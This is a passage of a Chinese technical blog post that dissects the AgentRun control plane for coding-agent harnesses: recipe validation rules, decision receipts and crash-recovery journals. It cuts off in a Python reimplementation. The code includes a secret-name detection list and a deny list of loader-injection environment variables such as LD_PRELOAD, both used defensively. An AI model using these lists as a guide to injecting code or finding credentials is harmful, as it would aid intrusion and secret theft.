---
title: 【AgentRun】控制面视角：一个 Harness 如何被接入、被评分、被审计
date: 2026-12-08 08:00:00
categories:
- 技术报告
tags:
- Harness Engineering
- AgentRun
- Harness 适配层
- Durable Execution
- Agent 决策审计
series: harness-engineering
description: 从 Parcha-ai/agentrun 的 62KB HARNESS.md 手册与 25 个 Agent 适配评级表出发，拆解"给 Agent 套壳"这件事的三个真问题：零代码接入如何被五条规则管住、决策如何凭据自证、崩溃后如何从日志续跑。
---

> **本篇属于 Harness Engineering 系列**。第 26 篇。
>
> **与已有文章的边界**：本系列已写过 2026-08-30 的《【vercel/eve】Filesystem-First Harness》、
> 2026-09-01 的《【Agent Orchestrator】26 个 Coding Agent 同台编排》、
> 2026-10-20 的《【cc-sdd】Spec 一次写、8 CLI 共用》、
> 2026-12-06 的《【Astron Agent】工作流 DSL 引擎架构》。
> 那几篇讲的是"某一个 Harness 怎么工作"。**本篇讲的是"Harness 之上的控制面"**——
> 当你要同时管 7 个已有的 Harness（Claude Code / Codex / OpenCode / pi / Goose / Cursor / Antigravity）时，
> 它们各自的启动方式、工具调用方式、计费方式、崩溃恢复方式都不一样，
> 你要怎么把这堆差异收敛成一层可治理、可评分、可审计的平面。
> 主角是 **Parcha-ai/agentrun**（1,379⭐ / Apache-2.0 / TypeScript / 8,206 blobs / 2026-12-08 仍在提交）。

---

## 一、引子：七个 Harness 摆在面前，你怎么管

假设你周一早上打开电脑，桌上摊着七样东西：

| Harness | 怎么启动 | 工具调用 | 模型计费 | 崩了怎么续 |
|---|---|---|---|---|
| Claude Code | `claude -p` | 走 MCP，权限弹窗 | Anthropic key | 会话在 `.claude/` 里，重开能读 |
| Codex | `codex exec` | 自己的一套 function call | ChatGPT 订阅 或 OpenAI key | 几乎没有 |
| OpenCode | `opencode run` | 会自己声明 MCP server | 任意 provider | 有 transcript |
| pi | `pi` | 内建工具 | 任意 provider | 有 session |
| Goose | `goose acp` | 要写它的 permission 文件 | OpenRouter | 会话可 load |
| Cursor | `cursor-agent` | 自己派生 `auth.json` | 订阅 | 无 |
| Antigravity | `agy acp` | 会自己请求 MCP | Gemini key | `session/load` |

现在你的老板说："这七个都接进来，统一管起来。谁在跑、谁要审批、谁超预算了、昨天那次崩溃的任务重跑了一遍吗？"

这一刻你才发现，**"给模型套个壳"这件事，真正难的不是壳，是壳与壳之间的差异**。

大部分 Agent 框架的做法是：为每个 Harness 写一个适配器，然后祈祷这些适配器永远同步。
而 `Parcha-ai/agentrun` 做了一件反过来的事：**它把"接一个 Harness"这件事本身变成了一个可被规则裁决的、零代码的、可被实测评分的对象**。

它有两个入口：

- **Recipe（配方）**：一个 JSON 文件，声明"这个 Agent 是什么、从哪下载、装哪、用什么环境变量、哪个 key 归它"。
  **你不写一行代码。** 服务器按五条规则判完这个 JSON，判得过就装、判不过就拒绝并给出错误码。
- **Harness Module（模块）**：一个小包，给 recipe 描述不了的 Agent 用（Cursor 那种会自己派生凭据文件的）。

有意思的是第三条路：**Harness Check**——一个把 recipe 装起来、真跑四轮对话、然后杀掉进程看它能不能续上的**实测评分器**。
AgentRun 自家维护了一张表，用它给 25 个 ACP Agent 打了分（本文第五节有完整数据）。

这就是本篇要拆的东西：**当 Harness 本身变成一种"可被治理的第三方资源"时，控制面长什么样。**

---

## 二、项目定位：不是又一个 Harness，是 Harness 之上的控制面

### 2.1 它自称什么

README 第一段写得很清楚：

> AgentRun is an open-source platform that supercharges your agents. It adds **self-improvement, durable execution and a control plane** on top of your favorite agent harness.

注意这三个词是并列的，不是修饰关系：

- **self-improvement**（自我改进）：跑完之后把"下次该怎么跑"留下来——一条 note、一个 skill、一个免掉推理循环的 workflow
- **durable execution**（持久化执行）：kill 掉服务器再起来，这个 run 接着走
- **control plane**（控制面）：审批、spend cap、一个控制台看所有 agent

而它自己**不是** Harness。它的 Harness 是别人的：Claude Code、Codex、OpenCode、pi、Goose、Cursor、Antigravity。

这个定位选择本身就是一个设计判断，值得单独说：

> **一个控制面的价值，取决于它能统一多少种底座。**
> 如果你只能统一一种底座，你不如直接改那个底座。
> AgentRun 选择站在"底座之上"，代价是必须处理所有底座的差异；
> 收益是底座可以随时换，而且换的时候不用重写上层。

### 2.2 在 Harness 6 件套矩阵里的位置

AgentRun 不属于 6 件套里的任何单一组件，它是**横切层**——但它的每一个横切能力都落在某个组件上：

| Harness 6 件套 | AgentRun 的对应物 | 在源码哪里 |
|---|---|---|
| **Rule**（团队政策） | Recipe 的 5 条规则 = 不可绕过的加载期门禁 | `packages/serve/src/harness-recipe.ts` |
| **Skill**（SOP） | `packages/agentrun/skills/agentrun-cli/SKILL.md` + run 后沉淀的 note/skill | `packages/dsl/skills/author/SKILL.md` |
| **Sub-Agent**（角色分工） | run adapter 层：每个 Harness 一个 adapter，能力用 `AdapterFacts` 声明 | `packages/serve/src/harness*.ts` |
| **Workflow**（接力赛） | `@parcha/agentrun-dsl`：类型化的 JSON 工作流 + 验证器 + 干跑 | `packages/dsl/src/workflow.ts`（259 KB） |
| **Script**（硬关卡） | `harness-check`：实测评分器，不通过就别想上线 | `packages/serve/src/harness-check.ts` |
| **MCP**（外部桥接） | Host 工具走 MCP 注入，agent 自己的工具被关掉 | `packages/serve/src/harness-egress.ts` |

这意味着：写 AgentRun 这一篇，实际上是**同时补齐了 Rule、Sub-Agent、Script 三个组件的横切视角**，
而这三块恰好是全库覆盖最薄的地方（Rule 3 篇 / Sub-Agent 3 篇 / Script 6 篇）。

### 2.3 Less is More 检查：哪些代码是"模型自己能学会的"，哪些是"外部物理世界必需的"

Bitter Lesson 视角下，一个 Harness 里的代码分两类：

**模型自己能学会的（应该被删掉）：**
- 提示词模板、few-shot 示例、"你是一个专业的代码审查员"
- 任务分解策略、思维链模板

**外部物理世界必需的（必须写）：**
- 怎么把一个二进制进程启动起来，并且知道它什么时候死了
- 怎么在它崩溃之后让它续上，而不是从头再烧一遍 token
- 怎么确保它读不到它不该读的文件、拿不到它不该拿的 key
- 怎么知道它这一轮到底花了多少钱
- 怎么证明"它当时看到的输入是这一份"，而不是另一份

AgentRun 的 8,206 个 blob 里，绝大部分落在第二类。
这是它值得写的原因——**它没有和模型较劲，它在和进程、文件系统、密钥、时钟较劲。**

---

## 三、架构分析：三层平面，机制与策略的切分

### 3.1 总体结构

```mermaid
graph TB
    subgraph L1["🖥️ 控制层 Control Plane"]
        A1["📊 Console<br/>谁在跑 / 谁要审批 / 花了多少"]
        A2["🔑 Key Vault<br/>按 harness 分槽的 key"]
        A3["💰 Spend Cap<br/>代理记账 / 预算拦截"]
    end

    subgraph L2["🔌 适配层 Adapter Layer"]
        B1["🧩 Harness Module<br/>recipe 描述不了的 Agent"]
        B2["📄 Harness Recipe<br/>零代码 JSON 配方"]
        B3["⚙️ Built-in Adapters<br/>claude-agent / codex / opencode / pi"]
    end

    subgraph L3["🧠 执行层 Execution Layer"]
        C1["📦 @parcha/agentrun-dsl<br/>类型化工作流 + 验证器 + 干跑"]
        C2["🛡️ Recovery Driver<br/>journal / 世代 / 崩溃续跑"]
        C3["🧾 Decision Receipt<br/>决策凭据自证"]
    end

    subgraph L4["🌍 物理层 Physical World"]
        D1["💻 沙箱 / 桌面 / 手机 / 浏览器"]
        D2["🔌 MCP 工具面"]
    end

    A1 --> L2
    A2 --> L2
    A3 --> B1
    A2 --> B2
    L2 --> C1
    C1 --> C2
    C1 --> C3
    C2 --> D1
    C3 --> D1
    B1 --> D2
    B2 --> D2

    style A1 fill:#C7CEEA,stroke:#8A93C4,color:#333
    style A2 fill:#C7CEEA,stroke:#8A93C4,color:#333
    style A3 fill:#C7CEEA,stroke:#8A93C4,color:#333
    style B1 fill:#FFDAB9,stroke:#D4A574,color:#333
    style B2 fill:#FFDAB9,stroke:#D4A574,color:#333
    style B3 fill:#FFDAB9,stroke:#D4A574,color:#333
    style C1 fill:#E8D5F5,stroke:#B695C9,color:#333
    style C2 fill:#E8D5F5,stroke:#B695C9,color:#333
    style C3 fill:#E8D5F5,stroke:#B695C9,color:#333
    style D1 fill:#B5EAD7,stroke:#7FBCA4,color:#333
    style D2 fill:#B5EAD7,stroke:#7FBCA4,color:#333
    style L1 fill:#F5F5F5,stroke:#CCC,color:#333
    style L2 fill:#F5F5F5,stroke:#CCC,color:#333
    style L3 fill:#F5F5F5,stroke:#CCC,color:#333
    style L4 fill:#F5F5F5,stroke:#CCC,color:#333
```

### 3.2 机制 vs 策略：AgentRun 最核心的一刀

`packages/serve/src/harness.ts` 里有一句注释，是整个项目的设计宣言：

> The facts are the kernel's `AdapterFacts`: what your harness is, **stated once**. serve reads them and never branches on your harness's name.

**"serve 读这些事实，从不按你的 harness 名字分支。"**

这句话的分量在于：它把"针对某个 Harness 的特殊处理"从代码分支里搬到了**数据**里。

一个 Harness 用 `AdapterFacts` 声明自己的 12 条事实，其中最有意思的几条：

| 事实 | 上游原文含义 | 为什么重要 |
|---|---|---|
| `wire` | 走哪种模型协议（`anthropic-messages` / `openai-responses`） | 决定这台服务器给它开哪把 key、开哪些模型 |
| `steer` | 回合进行中发的消息能不能插进当前回合 | ACP 没有 steer，ACP agent 必须说 `false`——**能力差异被显式声明，而不是靠 try/catch 猜** |
| `rerunsStarted` | 崩溃截断的调用能不能重跑 | 决定恢复策略，不是所有模型都能重跑 |
| `recoversCutAnswers` | 能恢复几个被输出上限截断的答案 | 同上 |
| `runMib` | 一次 run 占多少内存 | 服务器按内存准入多少个并发 run |
| `nativeTools` | 自己的哪些工具受哪个工具设置约束 | 一个 `acme_shell` 工具可以被绑到 `bash` 设置上 |
| `policy` | 模型请求可以带什么、可以发到这台服务器的哪把 key | 跨 Harness 的统一策略落点 |
| `install` | 安装命令和它的错误码 | 安装失败能报出可读的原因 |

**这就是"机制与策略分离"在 Agent 里的样子**：
- **机制**（在 `serve` 里，只写一遍）：怎么启动、怎么记账、怎么拦截、怎么恢复
- **策略**（在 `AdapterFacts` 里，每个 Harness 一份数据）：我是什么、我能做什么

**Less is More 的检验**：如果 serve 里出现 `if (harness === "claude-agent")` 这种分支，机制与策略的分离就失败了。
上游明确把这件事写进文档：serve 对任何 harness 的名字都不分支。

### 3.3 数据流：一次 run 的完整链路

```mermaid
graph TB
    U["👤 Owner<br/>提交一个 revision"]:::sky
    S["🖥️ serve 控制面<br/>记账 / 审批 / 准入"]:::lav
    R["📄 Recipe Loader<br/>五规则判定（下载之前）"]:::peach
    A["🔌 Adapter<br/>拿 harness 所有权"]:::peach
    P["🛡️ 模型代理<br/>转发 + 预算拦截"]:::mint
    J["🧾 Journal<br/>世代检查 + revision++"]:::lav
    K["💥 进程被 SIGKILL"]:::pink

    U -->|"1. 选 harness + workflow"| S
    S -->|"2. loadRecipe(recipe)"| R
    R -->|"3. 五规则判定"| R
    R -->|"4. ok / problems[]（带错误码）"| S
    S -->|"5. acquire()"| A
    A -->|"6. 转发模型请求"| P
    P -->|"7. 响应"| A
    A -->|"8. 准入外部调用（先落盘意图）"| J
    J -->|"9. commit: 世代检查 + revision++"| J
    A -.-> K
    K -.->|"10. 重启后重开 journal"| J
    J -->|"11. generation 检查 → 认领 → 续跑"| A
    A -->|"12. run 完成 + receipt + 成本"| U

    style U fill:#C7CEEA,stroke:#8A93C4,color:#333
    style S fill:#E8D5F5,stroke:#B695C9,color:#333
    style R fill:#FFDAB9,stroke:#D4A574,color:#333
    style A fill:#FFDAB9,stroke:#D4A574,color:#333
    style P fill:#B5EAD7,stroke:#7FBCA4,color:#333
    style J fill:#E8D5F5,stroke:#B695C9,color:#333
    style K fill:#FFB3C6,stroke:#D98BA3,color:#333
```

这条链路里有三个"物理世界必需"的时刻，值得单独点出来：

1. **加载期判定发生在下载之前** —— 上游注释原话是 `refusing by RECIPE_CODES before anything is downloaded`。
   这不是"下载完检查一下"，是"不信任任何东西，包括 URL 本身"。
2. **外部调用的意图先落盘，再真的发出去** —— 这样崩溃后才知道"这个调用可能已经发出去了"，
   可以对账而不是盲目重试。
3. **journal 重开时做世代检查** —— 旧进程还活着的时候新进程来了，会被 `generation` 挡住。
   这就是分布式系统里的 fencing token，只不过这里防的不是脑裂，而是"两个进程同时写一条 run"。

---

## 四、三个核心机制拆解

### 4.1 机制一：Recipe 五规则 —— 零代码接入的加载期门禁

这是 AgentRun 最值得抄的设计。一个 recipe 就是一个 JSON 文件，声明：

```json
{
  "id": "goose-lite",
  "label": "Goose Lite, a local-first agent",
  "release": {
    "version": "1.4.2",
    "archives": {
      "linux-x86_64": {
        "url": "https://example.org/goose-1.4.2.tar.gz",
        "format": "tar.gz",
        "sha256": "a3f1...",
        "cmd": "./goose"
      }
    }
  },
  "keys": [{ "name": "GOOSE_LITE_KEY", "env": "GOOSE_API_KEY" }],
  "env": { "LANG": "en_US.UTF-8" }
}
```

看起来平平无奇。但加载器会用**五条规则**判它，每条规则一个错误码：

| 规则 | 错误码 | 它在防什么 |
|---|---|---|
| 规则 1 | `RECIPE_KEY_NOT_OWN` | recipe 只能要**归自己**的 key，不能伸手拿服务器持有的 key |
| 规则 2 | `RECIPE_BINARY_UNPINNED` | 二进制必须由 sha256/sha512 **钉死**，不许拉"最新版本" |
| 规则 3 | `RECIPE_PATH_OUTSIDE` | 文件、状态目录、二进制都必须在它自己的地盘里 |
| 规则 4 | `RECIPE_INSTALLS_ITSELF` | recipe 不许自带安装步骤——安装由 owner 用一条命令做 |
| 规则 5 | `RECIPE_ENV_NOT_ALLOWLIST` | 环境变量是**白名单**，不是黑名单 |

上游的注释把每条规则的理由都写清楚了。举两个例子：

**规则 1 的深层理由**（`harness-recipe.ts` 原文）：

> Shaped as a key's name (a KEY, TOKEN, SECRET... segment), so the one cut every child's environment takes (secrets.ts withoutSecrets) keeps it out of every run's tools and every other child, wherever it is set.

翻译过来是：服务器给每个子进程切环境变量时，靠的是**变量名长得像不像密钥**这个判断。
所以 recipe 里的 key 名也必须是这个形状——否则这个 key 就成了漏网之鱼，会跟着 agent 的每一次工具调用漏给别的东西。

而 `keyShaped` 的判定用的是**分段**而不是后缀。`secret-name.ts` 的注释写得很细：

> Segments, not suffixes, so `MODAL_TOKEN_ID`, `FOO_TOKEN_BAR` and `MY_TOKEN_FILE` are secrets' names, and `CACHE_KEY_PREFIX` too, which is the cheaper error; `KEYBOARD`, `TOKENIZER`, `SECRETARY` and `PATTERN` are not.

这一段可以当成"命名即安全边界"的最佳教材：**规则本身要设计成"宁可多切、不可漏切"**，
因为多切的代价只是多设一个环境变量，漏切的代价是密钥泄露。

**规则 5 的实现**：环境变量分三个来源，白名单是三个集合的并：

```ts
// packages/serve/src/harness-recipe.ts
export const AGENT_VARS: Readonly<Record<"inherited" | "reserved" | "proxy", readonly string[]>> = Object.freeze({
  inherited: Object.freeze(["PATH", "LANG", "TZ"]),
  reserved: Object.freeze(["HOME", "TMPDIR", "XDG_CONFIG_HOME", "XDG_DATA_HOME",
                           "XDG_CACHE_HOME", "XDG_STATE_HOME", "GIT_CEILING_DIRECTORIES"]),
  proxy: Object.freeze([...PROXY_HOST_ENVS, "ANTHROPIC_API_KEY"]),
});
```

注意 `reserved` 那组——`HOME`、`TMPDIR` 这些是**适配器自己设的**（给 agent 一个私有 HOME），
recipe 想设就被规则 5 拒。`proxy` 那组是模型代理的地址和 key，recipe 也碰不到。

**这个设计的妙处**：一个 recipe 声明了这些，服务器就能保证这个 agent 进程**看不到**其他 harness 的任何东西。
不是靠"我们不传"，是靠"能传的只有一个白名单"。

**规则判定的输出是一组问题，不是一个错误**：

```ts
// 上游 checkRecipe 的返回结构
const problems: { code: RecipeCode; words: string }[] = [];
const say = (code: RecipeCode, words: string) => problems.push({ code, words });
```

一次把所有问题都报出来，作者改一遍就能过。
上游还特意用 `RECIPE_CODES` 这个**闭集**：

> A closed set: a new code widens it, so a consumer keeps a default branch; renaming one is a breaking change.

加错误码是"扩容"，改错误码名是"破坏性变更"。这条规则本身就是一个 API 设计的教科书写法。

### 4.2 机制二：Decision Receipt —— 让决策凭据自己解释自己

AgentRun 的 `packages/dsl/src/decision-receipts.ts` 回答了一个很具体的问题：

> **一年后我看到一条决策记录，怎么知道"它当时为什么这么选"？**

答案不是"重新问一次模型"（那会得到不同答案，还花钱），而是**凭据自带全部解释信息**。

一条 receipt 记 30+ 字段，本文只列最关键的几条：

| 字段 | 内容 |
|---|---|
| `id` | 请求的身份：执行路径 + kind + 该节点第几次请求 + **状态哈希**。同一个请求再问一次，id 相同 |
| `state_sha256` | **被问时状态**的规范 JSON 的 SHA-256 —— 是请求身份的一部分 |
| `questions` / `answers` | 问了什么（带类型）、答了什么（带置信度来源） |
| `rule` | 答案怎么变成动作的规则，**阈值也记在里面** |
| `action` | 规则作用出来的动作 |
| `state` / `state_cut` | 判官**实际看到的**状态，以及它为了塞进上下文窗口**砍掉了什么** |
| `confidence_source` | 置信度是判官自己说的，还是从概率推出来的 |
| `cost_usd` / `cost_basis` / `latency_ms` | 成本，以及成本是"provider 报的"还是"host 估的"还是"不知道" |

最狠的一条是 `state_cut`：

```ts
/** A state value a provider cut to fit its model's context before it sent the request:
 *  where it sits in the state (a JSON Pointer, RFC 6901), and its UTF-8 bytes as asked and as sent
 *  (its start and the provider's cut mark). */
export type DecisionStateCut = { path: string; bytes: number; sent_bytes: number };
```

**provider 悄悄砍掉了状态里的一部分，还把它记了下来。**
这解决的是一个真实到令人头疼的问题：Agent 行为异常时，你去查日志，发现"它好像没看到那段文本"——
原来是 provider 在发出去之前就把那段砍了，而没有任何地方记录过这件事。

### 4.3 机制二（续）：不调模型复算决策

有了 receipt 之后，`rederiveDecision` 可以**纯靠凭据重算出当时的动作**：

```ts
// packages/dsl/src/decision-receipts.ts
export function rederiveDecision(
  receipt: Pick<DecisionReceipt, "rule" | "answers" | "questions">
): unknown {
  const rule = receipt.rule;
  const answers = receipt.answers as Record<string, any>;
  if (!rule) return null;
  switch (rule.kind) {
    case "judge": return answersToValue(receipt.answers, receipt.questions as CompiledQuestions);
    case "pick": {
      const answer = answers.pick;
      if (!answer || typeof answer !== "object") return null;
      const choice = answer.choice;
      // The choice must be a string that names an option, or the none option. Anything else
      // (no string choice, or a choice in neither set) is a malformed answer, never a fail-open {index: -1}.
      if (typeof choice !== "string") return null;
      const none = rule.none !== null && choice === rule.none;
      if (!none && !rule.options.includes(choice)) return null;
      return { index: none ? null : rule.options.index(choice), none };
    }
    ...
  }
}
```

注意几处细节，都是"不 fail-open"的体现：

- **pick 拿不到字符串选项时返回 `null`，而不是 `{index: -1}`** —— 上游注释专门写了这一点。
  `-1` 是个看起来合法的下标，实际上是"我没选"。
- **route 缺少数值置信度时返回 `null`** —— 上游注释：

  > A missing or non-numeric confidence must not compare false and re-derive as SURE (a fail-open onto the chosen branch).

  `undefined < 0.6` 在 JS 里是 `false`，于是"不确定"会被当成"确定"，直接走上选中的分支。
  这是 JS 语言层面的一个真实陷阱，上游显式挡住了。

**为什么这条纪律重要**：一个 receipt 存了一年后被重算，如果重算逻辑和当初的逻辑有细微差别，
你得到的是一个"看起来有依据的错误结论"。返回 `null` 至少是诚实的。

### 4.4 机制三：Canonical Hash + Journal —— 崩溃后接着跑

`packages/dsl/src/recovery/` 是 AgentRun 的持久化执行实现。它的骨架只有三个文件，但设计非常干净。

**第一层：规范 JSON 哈希。** 同一个值，键的插入顺序不同，必须得到同一个哈希：

```ts
// packages/dsl/src/recovery/canonical-hash.ts
export const canonicalHash = (value: unknown): string =>
  createHash("sha256").update(canonicalJson(value)).digest("hex");
```

上游还留了**两个**口径的规范 JSON，并明确警告不能互换：

> Not interchangeable with `canonicalHash`: it writes an undefined member as `undefined` and never calls `toJSON`, and **both identities are persisted**.

一个用 `JSON.stringify` 的语义（`undefined` 记 null，会调 `toJSON`），一个手写（`undefined` 记字面量、键排序、不调 `toJSON`）。
两个哈希都会落盘——因为它们服务的场景不同，混用会导致同一个东西算出两个哈希。

**第二层：binding —— 一个 run 的身份。**

```ts
// packages/dsl/src/recovery/driver.ts
const bindingParts = (workflow: Workflow, bind: Record<string, unknown> | undefined) =>
  ({ engine: "frozen.v2", ledger: LEDGER_FORMAT, workflow, ...bind });

export function recoveryBinding(workflow: Workflow, bind?: Record<string, unknown>): string {
  return hash(bindingParts(workflow, bind));
}
```

上游注释解释了它的语义：

> What a run's binding covers: the workflow as authored and what the host binds beside it, **never the build**. A run resumes across a deploy, and is refused when one of these changed: **changing any of them is a new run**.

**"改了 workflow 就是另一个 run，不许接着跑。"** 这条纪律避免了最阴险的一类 bug：
跑到一半改了流程，然后接着跑，产出的是"半旧半新"的结果，谁也说不清。

**第三层：journal —— 单主 + 世代 + 整条替换。**

```ts
// packages/dsl/src/recovery/journal.ts
export async function openJournal(backend: JournalBackend, bound: RecoveryBinding): Promise<RecoveryJournal> {
  const release = await backend.acquire();
  ...
    if (existing && opened.binding !== bound.binding) throw bindingMismatch(...);
    opened.generation += 1;
    await backend.write(opened);
  ...
  const commit = async (change: (record, next) => void, parts?: ...) => {
    const record = await backend.read();
    if (!record || record.generation !== generation) throw new RecoveryError("Run owner generation is not acquired");
    const next = record.revision + 1;
    change(record, next);
    ...
    record.revision = next;
  };
}
```

三个不变量：

1. **单主**：`backend.acquire()` 拿所有权，已有活主就抛错
2. **世代检查**：`generation !== generation` 就拒 —— 旧进程醒来发现世代变了，知道自己被夺权了
3. **整条替换**：不是增量补丁，是"读出来 → 改 → 整条写回"，配合 revision 自增

上游还有一条很少见但很重要的注释，写在 `openJournal` 里：

> Writes run one at a time, in the order they were asked for, each with its checks: two asked for together never both pass a check the first one's commit would fail. A failed write does not stop the next, and one asked for before `close` still lands.

**"一起要的两个写，不会两个都通过第一个会失败的检查。"** 这是把"读-改-写"的竞态在应用层堵住了，
而不是靠数据库事务去赌。

---

## 五、可运行 MVP：三个机制各抽 60 行

下面这段 Python 是从上面三个机制里各抽掉噪声后剩下的核心。**它不 import 任何第三方库，`python3 agentrun_mvp.py` 直接跑。**

复刻的对应关系：

| MVP 部分 | 上游源文件 | 复刻了什么 |
|---|---|---|
| `check_recipe` | `packages/serve/src/harness-recipe.ts` | 5 条规则、6 个错误码、白名单 env |
| `key_shaped` | `packages/serve/src/secret-name.ts` | 分段式密钥名判定 |
| `rederive_decision` | `packages/dsl/src/decision-receipts.ts` | 不调模型复算 + 不 fail-open |
| `canonical_json` / `canonical_hash` | `packages/dsl/src/recovery/canonical-hash.ts` | 键序无关的规范 JSON |
| `Journal` / `Backend` | `packages/dsl/src/recovery/journal.ts` | 单主 + 世代 + revision + 整条替换 |

````python
#!/usr/bin/env python3
"""
agentrun_mvp.py — 从 Parcha-ai/agentrun 抽离的三个核心机制复刻

来源与对照：
  1) Recipe 5 规则引擎（零代码接入一个 Harness）
     上游: packages/serve/src/harness-recipe.ts
           RECIPE_CODES = {invalid, keys, binary, paths, install, env}
     上游语义: "refusing by RECIPE_CODES before anything is downloaded"
  2) Decision Receipt 重推导（不调模型复算决策）
     上游: packages/dsl/src/decision-receipts.ts
           rederiveDecision(receipt) -> action
  3) Canonical JSON + Journal 提交序列（durable 执行的最小骨架）
     上游: packages/dsl/src/recovery/canonical-hash.ts
           packages/dsl/src/recovery/journal.ts

跑法:  python3 agentrun_mvp.py
"""

from __future__ import annotations

import hashlib
import json
import re
from dataclasses import dataclass, field
from enum import Enum
from typing import Any

# ---------------------------------------------------------------------------
# 原语 1: Recipe 5 规则引擎
# ---------------------------------------------------------------------------


class RecipeCode(str, Enum):
    """上游 RECIPE_CODES 的一比一复刻（值刻意与上游一致，便于对照）。"""

    INVALID = "RECIPE_INVALID"
    KEYS = "RECIPE_KEY_NOT_OWN"
    BINARY = "RECIPE_BINARY_UNPINNED"
    PATHS = "RECIPE_PATH_OUTSIDE"
    INSTALL = "RECIPE_INSTALLS_ITSELF"
    ENV = "RECIPE_ENV_NOT_ALLOWLIST"


# 上游 harness.ts: HARNESS_ID_PATTERN
HARNESS_ID_PATTERN = r"^[a-z][a-z0-9-]{0,39}$"
# 上游 harness.ts: RESERVED_HARNESS_IDS（内建的 + serve 保留的）
RESERVED_HARNESS_IDS = frozenset(
    {"learning", "sdk", "cli", "codex-cli", "claude-code-cli", "workflow", "pi", "claude-agent", "codex", "opencode"}
)
# 上游 harness.ts: SDK_RUNTIMES 等 server 自己的前缀
SERVER_OWNED_PREFIXES = ("AGENTRUN_", "AGENT_MODEL_")
# 上游 secret-name.ts: SECRET_SEGMENTS（key 的名字必须像 key，形状化）
SECRET_SEGMENTS = ("KEY", "TOKEN", "SECRET", "PASSWORD", "PASSWD", "PASS", "PAT", "CREDENTIAL", "CREDENTIALS", "DSN")
# 上游 harness-recipe.ts: AGENT_VARS —— 环境变量白名单（分三部分来源）
AGENT_VARS = {
    "inherited": frozenset({"PATH", "LANG", "TZ"}),
    "reserved": frozenset(
        {"HOME", "TMPDIR", "XDG_CONFIG_HOME", "XDG_DATA_HOME", "XDG_CACHE_HOME", "XDG_STATE_HOME", "GIT_CEILING_DIRECTORIES"}
    ),
    "proxy": frozenset({"ANTHROPIC_HOST", "ANTHROPIC_BASE_URL", "ANTHROPIC_API_KEY"}),
}
# 上游 harness-recipe.ts: SET_BY_ADAPTER（适配器自己设的，recipe 不能碰）
SET_BY_ADAPTER = frozenset({"HOME", "TMPDIR", "XDG_CONFIG_HOME", "XDG_DATA_HOME", "XDG_CACHE_HOME", "XDG_STATE_HOME"})
# 上游 launchEnv —— 会改变进程加载/执行行为的变量，recipe 不能设
LAUNCH_ENV = frozenset({"LD_PRELOAD", "LD_LIBRARY_PATH", "DYLD_INSERT_LIBRARIES", "NODE_OPTIONS", "PYTHONPATH"})
# 上游 harness-recipe.ts: BINARY_FIELDS / INSTALL_FIELDS / ENV_FIELDS
BINARY_FIELDS = frozenset({"binary", "binaryUrl", "sha256", "binarySha256", "treeSha256", "cmd", "format", "url", "archive"})
INSTALL_FIELDS = frozenset({"install", "installScript", "postInstall", "setup", "preInstall"})
ENV_FIELDS = frozenset({"environment", "envVars", "shellEnv"})
# 上游 harness-archive.ts: ARCHIVE_FORMATS
ARCHIVE_FORMATS = ("tar.gz", "tar.bz2", "zip")
# 上游 harness-archive.ts: ARCHIVE_FIELDS
ARCHIVE_FIELDS = frozenset({"url", "format", "sha256", "sha512", "binarySha256", "treeSha256", "cmd", "args"})

SHA256 = re.compile(r"^[0-9a-f]{64}$")
SHA512 = re.compile(r"^[0-9a-f]{128}$")
KEY_NAME = re.compile(r"^[A-Z][A-Z0-9_]{0,63}$")
ENV_NAME = re.compile(r"^[A-Za-z_][A-Za-z0-9_]{0,63}$")
PLATFORM = re.compile(r"^(darwin|linux|windows)-(aarch64|x86_64)$")


@dataclass(frozen=True)
class Problem:
    """一条拒绝理由。code 决定它属于哪条规则，words 是给终端看的一句话。"""

    code: RecipeCode
    words: str

    def __str__(self) -> str:
        return f"[{self.code.value}] {self.words}"


def key_shaped(name: str) -> bool:
    """上游 secret-name.ts 的 keyShaped：名字里要有一段（按 `_` 分段）像 key 的词。

    上游注释解释了这个形状的意义：这样服务器"给每个子进程切掉环境变量"的那一步
    （withoutSecrets）才能保证它不会因为"名字长得不像密钥"而漏网。

    上游强调是"分段"而不是"后缀"：MODAL_TOKEN_ID / FOO_TOKEN_BAR / MY_TOKEN_FILE 都是密钥名，
    而 KEYBOARD / TOKENIZER / SECRETARY / PATTERN 不是。PWD 单独出现不算（那是 shell 的工作目录），
    但 DB_PWD 算。
    """
    segments = name.upper().split("_")
    if any(seg in SECRET_SEGMENTS for seg in segments):
        return True
    return len(segments) > 1 and segments[-1] == "PWD"


def server_owns(name: str) -> bool:
    """上游 serverKey：服务器自己持有的 key / 变量名。"""
    return name.startswith(SERVER_OWNED_PREFIXES) or name in AGENT_VARS["proxy"]


def is_plain(obj: Any) -> bool:
    return isinstance(obj, dict)


def check_recipe(recipe: Any) -> list[Problem]:
    """上游 loadRecipe 的规则部分：下载任何东西之前先把 recipe 判一遍。

    返回所有问题（不是一个）—— 上游用 problems 数组收集，最后一次性拒绝，
    这样作者能一次拿到全部问题，而不是修一个报一个。
    """
    problems: list[Problem] = []
    say = lambda code, words: problems.append(Problem(code, words))  # noqa: E731

    if not is_plain(recipe):
        return [Problem(RecipeCode.INVALID, "a recipe is a JSON object")]

    # --- 字段白名单：一个字段只可能触发 5 条规则里的一条 ---
    for field in recipe:
        if field in ("id", "label", "release", "args", "keys", "keyMethod", "env", "model", "signIn"):
            continue
        if field in INSTALL_FIELDS:
            say(
                RecipeCode.INSTALL,
                f'"{field}": a recipe runs no install step of its own; '
                f"its owner installs its release with agentrun harness install --recipe",
            )
        elif field in BINARY_FIELDS:
            say(
                RecipeCode.BINARY,
                f'"{field}": a recipe names no binary of its own; '
                f"the binary is its release's archive, pinned by sha256",
            )
        elif field in ENV_FIELDS:
            say(
                RecipeCode.ENV,
                f'"{field}": the agent\'s environment is an allowlist; '
                f"name each variable and its value in env",
            )
        else:
            say(RecipeCode.INVALID, f'"{field}" is not a recipe field')

    # --- id ---
    rid = recipe.get("id")
    if not isinstance(rid, str) or not re.match(HARNESS_ID_PATTERN, rid):
        say(RecipeCode.INVALID, f"id must match {HARNESS_ID_PATTERN}")
    elif rid in RESERVED_HARNESS_IDS:
        say(
            RecipeCode.INVALID,
            f"id {rid} is a harness AgentRun already has, or a name its runs carry; give yours its own",
        )

    label = recipe.get("label")
    if not isinstance(label, str) or not label.strip() or len(label) > 80 or re.search(r"[\x00-\x1f\x7f]", label):
        say(
            RecipeCode.INVALID,
            "label is the harness's name in a sentence, 1 to 80 characters, none a control character",
        )

    # --- 规则 2: 二进制必须被 pin 住 ---
    release = recipe.get("release")
    if not is_plain(release):
        say(
            RecipeCode.BINARY,
            "release names the agent's version and an archive per platform with its sha256 or sha512",
        )
    else:
        for platform, archive in (release.get("archives") or {}).items():
